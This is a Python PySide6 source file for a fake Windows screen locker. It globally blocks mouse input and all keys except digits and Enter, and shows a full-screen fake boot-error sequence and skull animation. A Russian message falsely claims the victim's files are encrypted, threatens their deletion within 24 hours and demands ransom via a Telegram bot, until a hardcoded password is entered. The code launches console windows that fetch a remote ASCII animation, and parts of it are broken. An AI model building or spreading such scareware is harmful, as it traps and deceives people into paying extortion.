import sys
import os
import subprocess
import time
import threading
import keyboard
import time

from PySide6.QtCore import Qt, QTimer
from PySide6.QtWidgets import (
    QApplication, QWidget, QLabel,
    QLineEdit, QVBoxLayout, QMessageBox
)
from PySide6.QtCore import QUrl
from PySide6.QtGui import QPixmap, QPalette, QBrush
from PySide6.QtMultimedia import QMediaPlayer, QAudioOutput
from pynput import mouse
from PySide6.QtMultimedia import QMediaPlayer
from PySide6.QtMultimedia import QSoundEffect
from PySide6.QtMultimedia import QSoundEffect
from PySide6.QtCore import QUrl
from PySide6.QtWidgets import QPlainTextEdit


PASSWORD = "100100"

allowed_keys = {'1','2', '3', '4', '5', '6', '7', '8', '9', '0', 'enter', }

def filter_keys(event):
    if event.name in allowed_keys:
        return True
    return False

keyboard.hook(filter_keys, suppress=True)
mouse_listener = mouse.Listener(suppress=True)
mouse_listener.start()



def play_intro():
    if os.name != "nt":
        return

    def open_cmd():
        try:
            subprocess.Popen(
                [
                    "cmd.exe",
                    "/c",
                    "curl ascii.live/rick"
                ],
                creationflags=subprocess.CREATE_NEW_CONSOLE
            )
        except Exception as error:
            print(error)

    for i in range(2):
        threading.Thread(
            target=open_cmd,
            daemon=True
        ).start()

        time.sleep(5 / 2)


class FakeLocker(QWidget):

    def update_background(self):
        pixmap = QPixmap("1.png")

        self.background.setGeometry(self.rect())

        self.background.setPixmap(
            pixmap.scaled(
                self.size(),
                Qt.AspectRatioMode.IgnoreAspectRatio,
                Qt.TransformationMode.SmoothTransformation
            )
        )

    def resizeEvent(self, event):
        self.update_background()
        super().resizeEvent(event)

    def update_background(self):
        pass

    def __init__(self):
        super().__init__()

        self.error_sound = QSoundEffect(self)
        self.error_sound.setSource(
            QUrl.fromLocalFile("pisk.mp3")
        )
        self.error_sound.setVolume(0.8)

        self.notice_sound = QSoundEffect(self)
        self.notice_sound.setSource(
            QUrl.fromLocalFile(os.path.abspath("pisk.mp3"))
        )
        self.notice_sound.setVolume(10.0)


        self.seconds = 24 * 60 * 60

        self.setWindowTitle("")
        self.setWindowFlags(
            Qt.WindowType.FramelessWindowHint
        )

        self.setStyleSheet("""
            QWidget {
                background-color: #050505;
                color: red;
                font-family: Segoe UI;
            }

            QLineEdit {
                background-color: #151515;
                border: 1px solid #444444;
                border-radius: 5px;
                color: red;
                padding: 13px;
                font-size: 17px;
            }

            QLabel#message {
                font-size: 25px;
                font-weight: bold;
            }

            QLabel#timer {
                color: #ff4545;
                font-family: Consolas;
                font-size: 34px;
                font-weight: bold;
            }

            QLabel#demo {
                color: #777777;
                font-size: 11px;
            }
        """)

        self.build_ui()

        self.message.hide()
        self.demo.hide()
        self.password.hide()
        self.status.hide()

        self.background = QLabel(self)
        self.background.hide()

        self.player = QMediaPlayer(self)
        self.audio = QAudioOutput(self)

        self.player.setAudioOutput(self.audio)
        self.player.setSource(
            QUrl.fromLocalFile(
                os.path.abspath("music.mp3")
            )
        )

        self.player.setLoops(QMediaPlayer.Loops.Infinite)

        self.audio.setVolume(50.0)
        self.player.play()

        self.audio.setVolume(50.0)
        self.player.play()

        self.timer = QTimer(self)
        self.timer.timeout.connect(self.update_timer)
        self.timer.start(2000)

        self.boot_text = [
            "Booting Windows . . .",
            "Boot error: 0x0352??37",
            "Boot error: 0x0266?1?",
            "Boot error: 0x0289?5??",
            "Boot error: 0x0144?812",
            "Boot error: 0x0150974?",
            "Boot error: 0x03871700",
            "Boot error: 0x070088??",
            "Boot error: 0x048D3618",
            "Memory section at address 0x0424* is locked!",
            "Service UXCryptor started.",
            "",
            "* Windows blocked!"
        ]

        self.boot_index = 0

        self.boot_screen = QLabel(self)
        self.boot_screen.setGeometry(self.rect())
        self.boot_screen.setAlignment(
            Qt.AlignmentFlag.AlignLeft |
            Qt.AlignmentFlag.AlignTop
        )
        self.boot_screen.setStyleSheet("""
            background-color: rgba(0, 0, 0, 150);
            color: white;
            font-family: Consolas;
            font-size: 20px;
            padding: 35px;
        """)

        self.boot_index = 0

        self.boot_timer = QTimer(self)
        self.boot_timer.timeout.connect(self.print_boot_text)
        self.boot_timer.start(100)

    def build_ui(self):

        layout = QVBoxLayout(self)
        layout.setAlignment(Qt.AlignmentFlag.AlignCenter)
        layout.setContentsMargins(30, 30, 30, 30)
        layout.setSpacing(22)

        self.message = QLabel(
            "привет, все твои файлы зашифрованы\n"
            "если хочешь жить пиши за откупом\n"
            "у тебя ровно 24 часа после запуска програмы\n"
            "если попытаешься что то сделать моментом сносим файлы\n\n"
            "за откупом @AteriscodesBot"
        )

        self.message.setObjectName("message")
        self.message.setAlignment(
            Qt.AlignmentFlag.AlignCenter
        )
        self.message.setWordWrap(True)

        layout.addWidget(self.message)

        self.demo = QLabel(
            ""
        )
        self.demo.setObjectName("")
        self.demo.setAlignment(
            Qt.AlignmentFlag.AlignCenter
        )

        layout.addWidget(self.demo)

        self.password = QLineEdit()
        self.password.setPlaceholderText(
            "пароль"
        )
        self.password.setEchoMode(
            QLineEdit.EchoMode.Password
        )
        self.password.setMaximumWidth(350)
        self.password.setAlignment(
            Qt.AlignmentFlag.AlignCenter
        )

        self.password.returnPressed.connect(
            self.check_password
        )

        layout.addWidget(
            self.password,
            alignment=Qt.AlignmentFlag.AlignCenter
        )

        self.status = QLabel("")
        self.status.setAlignment(
            Qt.AlignmentFlag.AlignCenter
        )

        layout.addWidget(self.status)

    def update_timer(self):

        self.seconds = max(0, self.seconds - 1)

        hours = self.seconds // 3600
        minutes = (self.seconds % 3600) // 60
        seconds = self.seconds % 60

        self.countdown.setText(
            f"{hours:02}:{minutes:02}:{seconds:02}"
        )

    def check_password(self):

        entered = self.password.text()

        if entered != PASSWORD:
            self.error_sound.play()

            QMessageBox.warning(self, "Windows", "попытки обмануть систему делают только хуже)")
            self.password.clear()
            self.password.setFocus()
            return

        else:

            self.timer.stop()
            self.close()

        self.player.play()

    def print_boot_text(self):
        if self.boot_index < len(self.boot_text):
            current = self.boot_screen.text()
            line = self.boot_text[self.boot_index]

            self.boot_screen.setText(current + line + "\n")
            self.boot_index += 1
        else:
            self.boot_timer.stop()
            self.boot_screen.hide()
            self.show_skull()

    def show_skull(self):
        self.boot_screen.hide()
        self.message.hide()
        self.demo.hide()
        self.password.hide()
        self.status.hide()
        self.skull = QPlainTextEdit(self)

        self.skull_text = r"""

                    .;;;;;;.
                   .;;;;;;;;.
                  .;;;;' ';;;;.
                 .;;;;'   ';;;;.
                .;;;;'     ';;;;.
               .;;;;'       ';;;;.           000000000\
              .;;;;'         ';;;;.         00000000000\
             .;;;;'           ';;;;.       0000000000000
            .;;;;'             ';;;;.     / 00000000000
           .;;;;'               ';;;;.   /  D0000000000
          .;;;;'.               .';;;;. /    D00000000
          ';;;;;;;;.         .;;;;;;;;'/      D0000000
           ';;;;;;;;;;.   .;;;;;;;;;;'/       D0000000
           .;;;;;;;;;;;;;;;;;;;;;;;;;#         D0000
          .;;;;;;;;;;;;;;;;;;;;;;;;;;#         DOO00
         .;;;;;;;;;;;;;;;;;;;;;;;;;;#/         DOO0
         ;;;;;;;;;;;;;;;;;;;;;;;;;;##          000
         ;;;;;;;;;;;;;;;;;;;;;;;;;;:#          000
         ;;;;;;;;;;;;;;;;;;;;;;;;;;:#          00
         ';;;;;;;;;;;;;;;;;;;;;;;;;:#          0 
          ';;;;;;;;;;;;;;;;;;;;;;;;:#
           ';;;;;;;;;;;;;;;;;;//;//;#
        """

        self.skull.setPlainText(self.skull_text)
        self.skull.setReadOnly(True)
        self.skull.setGeometry(0, 0, 850, 700)
        self.skull.setStyleSheet(
                    """
                    QPlainTextEdit {
                        background: transparent;
                        color: white;
                        border: none;
                        font-family: Consolas;
                        font-size: 15px;
                    }
                """
                )
        QTimer.singleShot(700, self.make_skull_red)

        self.skull.raise_()
        self.skull.show()

    def make_skull_red(self):
        self.skull.setStyleSheet(
            """
            QPlainTextEdit {
                background: transparent;
                color: red;
                border: none;
                font-family: Consolas;
                font-size: 15px;
            }
        """
        )

        QTimer.singleShot(400, self.finish_skull)

    def finish_skull(self):
        self.skull.hide()

        self.message.show()
        self.demo.show()
        self.password.show()
        self.status.show()
        self.password.setFocus()


if __name__ == "__main__":

    app = QApplication(sys.argv)

    app.setApplicationName("WinLock")

    play_intro()

    window = FakeLocker()
    window.showFullScreen()

    sys.exit(app.exec())
